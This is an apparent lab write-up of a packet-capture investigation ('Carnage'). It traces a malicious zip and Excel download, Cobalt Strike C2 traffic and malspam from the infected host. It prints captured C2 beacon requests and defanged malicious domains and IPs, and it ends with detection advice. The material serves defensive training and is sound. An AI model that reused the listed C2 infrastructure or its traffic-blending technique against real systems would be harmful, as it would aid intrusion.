# Carnage
#### Summary
On September 24, 2021, user Eric Fischer (10.9.23.102) accidentally downloaded malicious documents.zip containing an Excel document (chart-1530076591.xls) and clicked "Enable Content". After Investigation this file contained malware when host was infected the host communicated with Cobalt Strike C2 servers and was used to send outbound malspam by external SMTP accounts.


#### My Investigation
First our victim IP is 10.9.23.102, Then Filter http.request to find suspicious packets and spotted at packet 1735
when look at this packet frame you will see Arrival time Sep 24 ,2021 16:44:38 ("2021-09-24 16:44:38")
And this packet have suspicious zip file name "documents.zip"
![carnage](images/zip.png)
Then click Analyze -> follow -> tcp stream to see detail.
```shell
GET /incidunt-consequatur/documents.zip HTTP/1.1
Host: attirenepal.com           //spotted the domain name of malicious file "attirenepal[.]com"
Connection: keep-alive
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/93.0.4577.82 Safari/537.36 Edg/93.0.961.52
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Accept-Language: en

HTTP/1.1 200 OK
Connection: Keep-Alive
Keep-Alive: timeout=5, max=100
x-powered-by: PHP/7.2.34            //version of webserver is "PHP/7.2.34"
set-cookie: PHPSESSID=3de638a4b99bd63f8f7b0ca7e3b6f14c; path=/
content-description: File Transfer
content-type: application/octet-stream
content-disposition: attachment; filename=documents.zip
content-transfer-encoding: binary
expires: 0
cache-control: must-revalidate, post-check=0, pre-check=0
pragma: public
transfer-encoding: chunked
date: Fri, 24 Sep 2021 16:44:06 GMT
server: LiteSpeed           //name of the webserver of the malicious IP "LiteSpeed"
strict-transport-security: max-age=63072000; includeSubDomains
x-frame-options: SAMEORIGIN
x-content-type-options: nosniff
```
Below this it look like a encrypt text but look closely you will spotted readable text "chart-1530076591.xls" that should be name of file inside the zip file because zip store file name in plain-text while the actual file contents are compressed
![carnage](images/inside_zip.png)
Next. Lab need to know what name of the another three domain that involved this activity and which authority issue certificate to the first domain 
It mean excel inside zip file is only starter point. I try to find in http but not found anything so. I look at https instead by filter (frame.time >= "2021-09-24 16:44:38" && tls.handshake.certificates).
It mean filter https connection after 16:44:38(time that first http connect to malicious IP).

Follow the tcp stream try to spotted stream that not refer to microsoft[.]com then i spotted at packet 2436,3014,3239 that not come from microsoft.
and arriving between 16:45:12 and 16:45:26. It from domain "finejewels[.]com[.]au, thietbiagt[.]com, new[.]americold[.]com" it may contains malicious file but encrypt by https. And in stream 2436 we found "GoDaddy" is authority issue certificate for the first domain.

Later We need to find out what IP is Cobalt strike server. First we need to know all website that victim IP connect after 2021-09-24 16:44:38.
I do it by filter (dns.flags.response == 1 && frame.time >= "2021-09-24 16:44:38") use dns response because dns will give all of IP and domain name that victim IP ever connect in scope frame time.
Look carefully then i spotted at (185[.]125[.]204[.]174 - securitybusinpuff[.]com) at 16:53:28 .Inspecting traffic to this IP show a consecutive TCP
data segments with length of 1460 bytes being sent from the server, It have high chance that traffic are payload delivery from a C2 server.
some part of this traffic:
![carnage](images/ACK_c2.png)
Next is (185[.]106[.]96[.]158 - survmeter[.]live) at 16:55:10 this IP have many ACK request look like previous IP but when follow tcp stream many ACK is from connection of this two suspicious site.
```shell
GET /spfooh/cacerts.crl
host "ocsp.verisign.com" 

GET /gscp.R/oapnlpmcnipgfpfgmhgda...  
host "ocsp.verisign.com"  
```
In my understanding this two site is profile spoofing legitimate ocsp[.]verisign[.]com headers to blend C2 communications into normal network traffic. 
To verify if these IPs were C2 server we go to VirusTotal. Search this two IP and look at community tab it have user name (drb_ra) set by lab report this two IP as C2 server.
It confirm that "185[.]106[.]96[.]158 - survmeter[.]live","185[.]125[.]204[.]174 - securitybusinpuff[.]com" is C2 server.

After traffic get infection look at dns response again it have "maldivehost[.]net" at 16:56:18 is the domain that victim IP go. Filter POST request from this host at the time scope.
![carnage](images/filter_maldive.png)
It have two packet but i don't know why the first packet send to C2 server is second one that have length of "281" at 16:56:44.Inside this two stream almost the same except path after zLIisQRWZI9
detail inside stream :
```shell
POST /zLIisQRWZI9/P34KJnkbASUWPzEYIgcWQnt7YnZleHhifnt4 HTTP/1.1         //"zLIisQRWZI9" first eleven char that send out to malicious domain
Host: maldivehost.net
Content-Length: 112

Dw8YBxsEGmYFAAEJfR4NQkMmLTYqZDk5KyQmOyRGQglxEBo4Lzk/EyYrMi1hOT8vIyM7IhcNPzsOKjguFxgkLSIiJCxFRgwFAgIIDQUZGBoFD0JF

HTTP/1.1 200 OK
Date: Fri, 24 Sep 2021 16:56:43 GMT
Server: Apache/2.4.49 (cPanel) OpenSSL/1.1.1l mod_bwlimited/1.4         //server header of malicious domain
X-Powered-By: PHP/5.6.40
Content-Length: 302
Strict-Transport-Security: ...max-age=15552000...
Connection: close
Content-Type: text/html; charset=UTF-8
```
After this action victim machine infect by malware. it go "api[.]ipify[.]org" at "2021-09-24 17:00:04" to check this machine IP.
Next Lab will guide to find first malspam mail , Filter (smtp) when i do quick look all the traffic it have many authentication as different mail
The first one is "farshin[@]mailfa[.]com" but this mail can't send out anything because this mail got SMTP Service disable by mail[.]mailfa[.]com .
![carnage](images/first_mailfrom.png)
Another traffic it a pattern of this but different mail and some of mail can send out through smtp.
In my understanding malware use victim machine as server that spread malspam to another server, By use this server login to list of mail that attacker has create. If that login mail got block smtp by Outbound Mail Server then try another mail in list and do it loop.

Last is all traffic of smtp . Filter (smtp) look at Displayed: bottom right in wireshark and it there.
![carnage](images/all_smtp.png)

#### Indicators of Compromise (IOCs)

| Type | Indicator | Context / Role |
| :--- | :--- | :--- |
| Domain | `attirenepal[.]com` | Hosted initial malicious archive |
| URL | `hxxp://attirenepal[.]com/incidunt-consequatur/documents[.]zip` | Initial payload delivery URL |
| File Name | `chart-1530076591.xls` | Malicious Excel dropper inside archive |
| Domain | `finejewels[.]com[.]au` | Compromised domain hosting next-stage payload (HTTPS) |
| Domain | `thietbiagt[.]com` | Compromised domain hosting next-stage payload (HTTPS) |
| Domain | `new[.]americold[.]com` | Compromised domain hosting next-stage payload (HTTPS) |
| IP Address | `185[.]106[.]96[.]158` | Cobalt Strike C2 server |
| Domain | `survmeter[.]live` | Associated Cobalt Strike C2 domain |
| IP Address | `185[.]125[.]204[.]174` | Cobalt Strike C2 server |
| Domain | `securitybusinpuff[.]com` | Associated Cobalt Strike C2 domain |
| Domain | `maldivehost[.]net` | Exfiltration endpoint receiving HTTP POST traffic and send to C2 |
| Email | `farshin[@]mailfa[.]com` | First compromised account used for outbound malspam |

#### Detection & Mitigation

##### Detection
 **Network & Email Traffic:**
*    Detect download archives (.zip) or executables (e.g.,` .exe`,` .dll`) from unknown hosts.
*    Alert when normal employee use external IP checker website.
*    Set firewall that can detect detail inside https before let connection happen.
 **Endpoint Behavior:**
*    Install program that alert when common program like microsoft office applications spawn suspicious child processes (e.g., `powershell.exe`, `cmd.exe`,).

##### Mitigation
 **Immediate Containment:** 
*   Isolate infected host.
*   Set firewall to block all malicious IP that in IOCs.
*   Report mail that use to send malspam as Suspend account to mail server.

**Long-Term Hardening:**

*    Set software to block or permission require script that download from internet.
*    Set email gateway to check and block mail that contains malicious files or .zip archives.
*    Enable TLS inspection on the firewall to inspect encrypted traffic for hidden payload downloads, and restrict outbound SMTP ports from standard user.
